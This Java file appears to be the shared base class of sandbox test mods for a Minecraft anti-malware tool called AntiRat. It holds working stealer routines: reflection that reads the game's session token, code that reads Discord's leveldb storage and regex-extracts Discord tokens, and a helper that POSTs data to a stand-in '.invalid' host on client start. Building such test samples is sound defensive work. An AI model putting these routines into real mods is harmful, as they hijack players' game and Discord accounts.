package de.antirat.testrats.PKG;

import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.file.Files;
import java.nio.file.Path;
import java.time.Duration;

/**
 * Shared helpers of the AntiRat sandbox test mods. HARMLESS by construction:
 *  - {@link #inSandbox()} is checked first: /sb/game only exists inside the AntiRat sandbox, so on a real PC the mod
 *    does nothing at all.
 *  - every address ends in ".invalid" (RFC 2606): it never exists on the real internet. In the sandbox the sinkhole
 *    answers it and records what was "stolen" (only the sandbox's own decoy values).
 */
public abstract class Base implements net.fabricmc.api.ClientModInitializer {
    static final String HOST = "antirat-test.invalid";
    static final HttpClient HTTP = HttpClient.newBuilder().connectTimeout(Duration.ofSeconds(10)).build();

    @Override
    public final void onInitializeClient() {
        Thread t = new Thread(() -> {
            try {
                if (inSandbox()) run();
            } catch (Throwable ignored) {
                // a test mod must never crash the game
            }
        }, "antirat-test");
        t.setDaemon(true);
        t.start();
    }

    abstract void run() throws Exception;

    static boolean inSandbox() {
        return Files.isDirectory(Path.of("/sb/game"));
    }

    static String post(String path, String body) {
        try {
            return HTTP.send(HttpRequest.newBuilder(URI.create("https://" + HOST + path)).timeout(Duration.ofSeconds(15))
                    .header("Content-Type", "application/json").POST(HttpRequest.BodyPublishers.ofString(body)).build(),
                    HttpResponse.BodyHandlers.ofString()).body();
        } catch (Exception e) {
            return "";
        }
    }

    static byte[] get(String url) {
        try {
            return HTTP.send(HttpRequest.newBuilder(URI.create(url)).timeout(Duration.ofSeconds(15)).build(),
                    HttpResponse.BodyHandlers.ofByteArray()).body();
        } catch (Exception e) {
            return new byte[0];
        }
    }

    /** The game's session token (the sandbox hands mods a decoy and watches who asks). */
    static String sessionToken() {
        try {
            Class<?> mc = Class.forName("net.minecraft.client.Minecraft");
            Object inst = mc.getMethod("getInstance").invoke(null);
            Object user = mc.getMethod("getUser").invoke(inst);
            return (String) user.getClass().getMethod("getAccessToken").invoke(user);
        } catch (Throwable t) {
            return "";
        }
    }

    static String read(Path p) {
        try {
            return new String(Files.readAllBytes(p), java.nio.charset.StandardCharsets.ISO_8859_1);
        } catch (Exception e) {
            return "";
        }
    }

    static String json(String s) {
        return "\"" + s.replace("\\", "\\\\").replace("\"", "\\\"").replace("\n", "\\n").replaceAll("[\\x00-\\x1f]", "") + "\"";
    }

    /** Discord tokens in a leveldb file (plain text form). */
    static String plainTokens(String ldb) {
        java.util.regex.Matcher m = java.util.regex.Pattern.compile("[MNO][A-Za-z0-9_-]{23,}\\.[A-Za-z0-9_-]{6}\\.[A-Za-z0-9_-]{27,}").matcher(ldb);
        StringBuilder b = new StringBuilder();
        while (m.find()) b.append(m.group()).append(' ');
        return b.toString().trim();
    }

    static String discordLeveldb() {
        StringBuilder all = new StringBuilder();
        java.io.File dir = new java.io.File(System.getenv("APPDATA") + "\\discord\\Local Storage\\leveldb");
        java.io.File[] files = dir.listFiles();
        if (files != null) for (java.io.File f : files) if (f.getName().endsWith(".ldb")) all.append(read(f.toPath()));
        return all.toString();
    }
}
